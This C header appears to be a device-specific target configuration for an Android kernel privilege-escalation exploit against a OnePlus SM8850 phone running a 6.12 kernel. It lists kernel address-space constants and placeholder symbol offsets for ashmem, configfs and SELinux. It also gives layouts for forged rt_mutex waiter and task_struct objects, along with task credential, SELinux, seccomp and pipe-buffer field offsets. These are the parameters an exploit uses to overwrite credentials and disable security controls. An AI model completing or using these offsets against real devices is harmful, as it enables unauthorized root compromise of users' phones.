#ifndef TARGET_H
#define TARGET_H

#define BUILD_VARIANT_LABEL "ace6t_ab14552068_4k"
#define BUILD_FINGERPRINT "oneplus/ace6t/ace6t:16/ab14552068:user/release-keys"

// === Kernel Address Space (verify with kallsyms) ===
// KIMAGE_TEXT_BASE: use `grep '_stext' kallsyms.txt` or
//   `grep '_text' kallsyms.txt` to get the kernel text base.
//   For GKI 4KB, typical values are 0xffffffc008000000 or 0xffffffc080000000.
#define KIMAGE_TEXT_BASE 0xffffffc008000000ULL  // TODO: VERIFY from kallsyms!
#define P0_PAGE_OFFSET 0xffffff8000000000ULL
#define P0_PHYS_OFFSET 0x80000000ULL
#define P0_KERNEL_PHYS_LOAD 0x80000000ULL
#define KERNELSNITCH_IDENTITY_START 0xffffff8000000000ULL
#define KERNELSNITCH_IDENTITY_END 0xffffff9000000000ULL
#define DIRECT_MAP_BASE 0xffffff8000000000ULL
#define DIRECT_MAP_END 0xffffff9000000000ULL
#define VMEMMAP_START 0xfffffffe00000000ULL

#define PSELECT_WAITER_WORD_SHIFT 1

// === Symbol Offsets (NEED KALLSYMS - see fill_offsets.py) ===
// These are offsets relative to KIMAGE_TEXT_BASE.
// Compute as: symbol_addr - KIMAGE_TEXT_BASE from kallsyms.
#define ASHMEM_MISC_FOPS_OFF 0xDEAD0000ULL       // TODO: ashmem_miscdev_fops
#define ASHMEM_FOPS_OFF 0xDEAD0001ULL            // TODO: ashmem_file_operations or ashmem_shm_fops
#define ASHMEM_IOCTL_OFF 0xDEAD0002ULL           // TODO: ashmem_ioctl
#define ASHMEM_COMPAT_IOCTL_OFF 0xDEAD0003ULL    // TODO: ashmem_compat_ioctl
#define ASHMEM_MMAP_OFF 0xDEAD0004ULL            // TODO: ashmem_mmap
#define ASHMEM_OPEN_OFF 0xDEAD0005ULL            // TODO: ashmem_open
#define ASHMEM_RELEASE_OFF 0xDEAD0006ULL         // TODO: ashmem_release
#define ASHMEM_SHOW_FDINFO_OFF 0xDEAD0007ULL     // TODO: ashmem_show_fdinfo
#define CONFIGFS_READ_ITER_OFF 0xDEAD0008ULL     // TODO: configfs_read_iter
#define CONFIGFS_BIN_WRITE_ITER_OFF 0xDEAD0009ULL // TODO: configfs_bin_write_iter
#define COPY_SPLICE_READ_OFF 0xDEAD000AULL       // TODO: copy_splice_read
#define NOOP_LLSEEK_OFF 0xDEAD000BULL            // TODO: noop_llseek or default_llseek
#define INIT_TASK_OFF 0xDEAD000CULL              // TODO: init_task
#define INIT_UTS_NS_OFF 0xDEAD000DULL            // TODO: init_uts_ns
#define EMPTY_ZERO_PAGE_OFF 0xDEAD000EULL        // TODO: empty_zero_page
#define ROOT_TASK_GROUP_OFF 0xDEAD000FULL        // TODO: root_task_group
#define SELINUX_BLOB_SIZES_OFF 0xDEAD0010ULL     // TODO: selinux_blob_sizes
#define SELINUX_ENFORCING_OFF 0xDEAD0011ULL      // TODO: selinux_enforcing
#define SECURITY_HOOK_HEADS_OFF 0xDEAD0012ULL    // TODO: security_hook_heads
#define KMALLOC_CACHES_OFF 0xDEAD0013ULL         // TODO: kmalloc_caches
#define ANON_PIPE_BUF_OPS_OFF 0xDEAD0014ULL      // TODO: anon_pipe_buf_ops

// === Computed Kernel Addresses ===
#define ASHMEM_MISC_FOPS (KIMAGE_TEXT_BASE + ASHMEM_MISC_FOPS_OFF)
#define ASHMEM_FOPS (KIMAGE_TEXT_BASE + ASHMEM_FOPS_OFF)
#define ASHMEM_IOCTL (KIMAGE_TEXT_BASE + ASHMEM_IOCTL_OFF)
#define ASHMEM_COMPAT_IOCTL (KIMAGE_TEXT_BASE + ASHMEM_COMPAT_IOCTL_OFF)
#define ASHMEM_MMAP (KIMAGE_TEXT_BASE + ASHMEM_MMAP_OFF)
#define ASHMEM_OPEN (KIMAGE_TEXT_BASE + ASHMEM_OPEN_OFF)
#define ASHMEM_RELEASE (KIMAGE_TEXT_BASE + ASHMEM_RELEASE_OFF)
#define ASHMEM_SHOW_FDINFO (KIMAGE_TEXT_BASE + ASHMEM_SHOW_FDINFO_OFF)
#define CONFIGFS_READ_ITER (KIMAGE_TEXT_BASE + CONFIGFS_READ_ITER_OFF)
#define CONFIGFS_BIN_WRITE_ITER (KIMAGE_TEXT_BASE + CONFIGFS_BIN_WRITE_ITER_OFF)
#define COPY_SPLICE_READ (KIMAGE_TEXT_BASE + COPY_SPLICE_READ_OFF)
#define NOOP_LLSEEK (KIMAGE_TEXT_BASE + NOOP_LLSEEK_OFF)
#define INIT_TASK (KIMAGE_TEXT_BASE + INIT_TASK_OFF)
#define INIT_UTS_NS (KIMAGE_TEXT_BASE + INIT_UTS_NS_OFF)
#define EMPTY_ZERO_PAGE (KIMAGE_TEXT_BASE + EMPTY_ZERO_PAGE_OFF)
#define ROOT_TASK_GROUP (KIMAGE_TEXT_BASE + ROOT_TASK_GROUP_OFF)
#define SELINUX_BLOB_SIZES (KIMAGE_TEXT_BASE + SELINUX_BLOB_SIZES_OFF)
#define SELINUX_ENFORCING (KIMAGE_TEXT_BASE + SELINUX_ENFORCING_OFF)
#define SECURITY_HOOK_HEADS (KIMAGE_TEXT_BASE + SECURITY_HOOK_HEADS_OFF)
#define KMALLOC_CACHES (KIMAGE_TEXT_BASE + KMALLOC_CACHES_OFF)
#define ANON_PIPE_BUF_OPS (KIMAGE_TEXT_BASE + ANON_PIPE_BUF_OPS_OFF)

// === SLIDE Offsets (NEED KALLSYMS) ===
#define SLIDE_NFULNL_LOGGER_OFF 0xDEAD0015ULL     // TODO
#define SLIDE_LOGGERS_0_1_OFF 0xDEAD0016ULL       // TODO
#define SLIDE_RANDOM_BOOT_ID_DATA_OFF 0xDEAD0017ULL // TODO
#define SLIDE_INIT_TASK_OFF INIT_TASK_OFF
#define SLIDE_ROOT_TASK_GROUP_OFF ROOT_TASK_GROUP_OFF
#define SLIDE_SYSCTL_BOOTID_OFF 0xDEAD0018ULL     // TODO

// === SLIDE Computed Addresses ===
#define SLIDE_NFULNL_LOGGER_IMAGE (KIMAGE_TEXT_BASE + SLIDE_NFULNL_LOGGER_OFF)
#define SLIDE_LOGGERS_0_1_IMAGE (KIMAGE_TEXT_BASE + SLIDE_LOGGERS_0_1_OFF)
#define SLIDE_RANDOM_BOOT_ID_DATA_IMAGE (KIMAGE_TEXT_BASE + SLIDE_RANDOM_BOOT_ID_DATA_OFF)
#define SLIDE_INIT_TASK_IMAGE (KIMAGE_TEXT_BASE + SLIDE_INIT_TASK_OFF)
#define SLIDE_ROOT_TASK_GROUP_IMAGE (KIMAGE_TEXT_BASE + SLIDE_ROOT_TASK_GROUP_OFF)
#define SLIDE_SYSCTL_BOOTID_IMAGE (KIMAGE_TEXT_BASE + SLIDE_SYSCTL_BOOTID_OFF)

// === Custom Kernel Page Layout ===
#define LOCK_OFF 0x1350
#define W0_OFF 0x2220
#define FOPS_OFF 0x1000
#define SCRATCH_OFF 0x3000
#define RIGHT_OFF 0x4440
#define LEFT_OFF 0x5550
#define FAKE_TASK_OFF 0x3200

// === Waiter Struct Offsets (wait_queue_entry) ===
// Verified for 6.12 aarch64, same as caiman/blazer
#define WAITER_LOCAL_OFF 0x80
#define WAITER_TREE_ENTRY_OFF 0x00
#define WAITER_PI_TREE_ENTRY_OFF 0x18
#define WAITER_TASK_OFF 0x30
#define WAITER_LOCK_OFF 0x38
#define WAITER_WAKE_STATE_OFF 0x40
#define WAITER_PRIO_OFF 0x44
#define WAITER_DEADLINE_OFF 0x48
#define WAITER_WW_CTX_OFF 0x50

// === Fake Waiter Tree Offsets (rb_node / rt_mutex_waiter) ===
#define FAKE_WAITER_TREE_PRIO_OFF 0x18
#define FAKE_WAITER_TREE_DEADLINE_OFF 0x20
#define FAKE_WAITER_PI_TREE_ENTRY_OFF 0x28
#define FAKE_WAITER_PI_TREE_PRIO_OFF 0x40
#define FAKE_WAITER_PI_TREE_DEADLINE_OFF 0x48
#define FAKE_WAITER_TASK_OFF 0x50
#define FAKE_WAITER_LOCK_OFF 0x58
#define FAKE_WAITER_WAKE_STATE_OFF 0x60
#define FAKE_WAITER_WW_CTX_OFF 0x68

// === Fake Task Struct Offsets ===
// WARNING: These are from caiman template (Google Tensor). May differ for
// SM8850 depending on CONFIG options. Verify on device or recompute from
// struct task_struct in include/linux/sched.h of matching kernel source.
#define FAKE_TASK_USAGE_OFF 0x40
#define FAKE_TASK_PRIO_OFF 0x84
#define FAKE_TASK_NORMAL_PRIO_OFF 0x8c
#define FAKE_TASK_TASK_GROUP_OFF 0x348
#define FAKE_TASK_PI_LOCK_OFF 0x924       // TODO: differs from blazer (0x90c)
#define FAKE_TASK_PI_WAITERS_OFF 0x938    // TODO: differs from blazer (0x920)
#define FAKE_TASK_PI_TOP_TASK_OFF 0x948
#define FAKE_TASK_PI_BLOCKED_ON_OFF 0x950

// === Configfs Struct Offsets ===
#define CFG_PAGE_OFF 16
#define CFG_NEEDS_READ_FILL_OFF 80
#define CFG_BIN_BUFFER_OFF 88
#define CFG_BIN_BUFFER_SIZE_OFF 96
#define CFG_CB_MAX_SIZE_OFF 100

// === task_struct Field Offsets (verified from OnePlus SM8850 6.12 source) ===
#define MM_OWNER_OFF 1032
#define TASK_PID_OFF 0x618
#define TASK_TGID_OFF 0x61c
#define TASK_REAL_PARENT_OFF 0x628
#define TASK_ATOMIC_FLAGS_OFF 0x5d8
#define TASK_REAL_CRED_OFF 0x818
#define TASK_CRED_OFF 0x820
#define TASK_COMM_OFF 0x830
#define TASK_TASKS_OFF 0x550
#define TASK_THREAD_INFO_FLAGS_OFF 0x00
#define TASK_SECCOMP_OFF 0x8e8

// === Credential / SELinux / Seccomp Field Offsets ===
#define CRED_UID_OFF 8
#define CRED_SECUREBITS_OFF 40
#define CRED_CAPS_OFF 48
#define CRED_SECURITY_OFF 128
#define SELINUX_CRED_BLOB_OFF 0
#define SELINUX_CRED_OSID_OFF 0
#define SELINUX_CRED_SID_OFF 4
#define SECCOMP_MODE_OFF 0x00
#define SECCOMP_FILTER_COUNT_OFF 0x04
#define SECCOMP_FILTER_OFF 0x08
#define TIF_SECCOMP_BIT 11
#define PFA_NO_NEW_PRIVS_BIT 0

// === struct page / Slab Offsets ===
#define STRUCT_PAGE_SIZE 0x40
#define STRUCT_PAGE_COMPOUND_HEAD_OFF 0x08
#define STRUCT_SLAB_CACHE_OFF 0x08
#define STRUCT_PAGE_TYPE_OFF 0x30

// === Pipe Buffer / Pipe Inode Info Offsets ===
// From caiman template (6.12 kernel). Verify if pipe-related bugs exist.
#define PIPE_BUFFER_SIZE 0x28
#define PIPE_BUFFER_SLOTS 32
#define PIPE_BUF_FLAG_CAN_MERGE 0x10
#define PIPE_INODE_INFO_STRUCT_SIZE 0xb8
#define PIPE_INODE_INFO_SIZE 0xc0
#define PIPE_INODE_INFO_SLOTS_PER_PAGE 21
#define PIPE_HEAD_OFF 0x60
#define PIPE_TAIL_OFF 0x64
#define PIPE_MAX_USAGE_OFF 0x68
#define PIPE_RING_SIZE_OFF 0x6c
#define PIPE_NR_ACCOUNTED_OFF 0x70
#define PIPE_READERS_OFF 0x74
#define PIPE_WRITERS_OFF 0x78
#define PIPE_FILES_OFF 0x7c
#define PIPE_TMP_PAGE_OFF 0x90
#define PIPE_BUFS_OFF 0xa8
#define PIPE_USER_OFF 0xb0

// === file_operations Field Offsets (verified from OnePlus SM8850 6.12 fs.h) ===
// These match caiman (CONFIG_COMPAT enabled), NOT blazer (no CONFIG_COMPAT).
#define FOPS_OWNER_OFF 0x00
#define FOPS_LLSEEK_OFF 0x08
#define FOPS_READ_OFF 0x10
#define FOPS_WRITE_OFF 0x18
#define FOPS_READ_ITER_OFF 0x20
#define FOPS_WRITE_ITER_OFF 0x28
#define FOPS_IOCTL_OFF 0x50
#define FOPS_COMPAT_IOCTL_OFF 0x58
#define FOPS_MMAP_OFF 0x60
#define FOPS_OPEN_OFF 0x68
#define FOPS_RELEASE_OFF 0x78
#define FOPS_SPLICE_READ_OFF 0xb8
#define FOPS_SHOW_FDINFO_OFF 0xd8

#endif
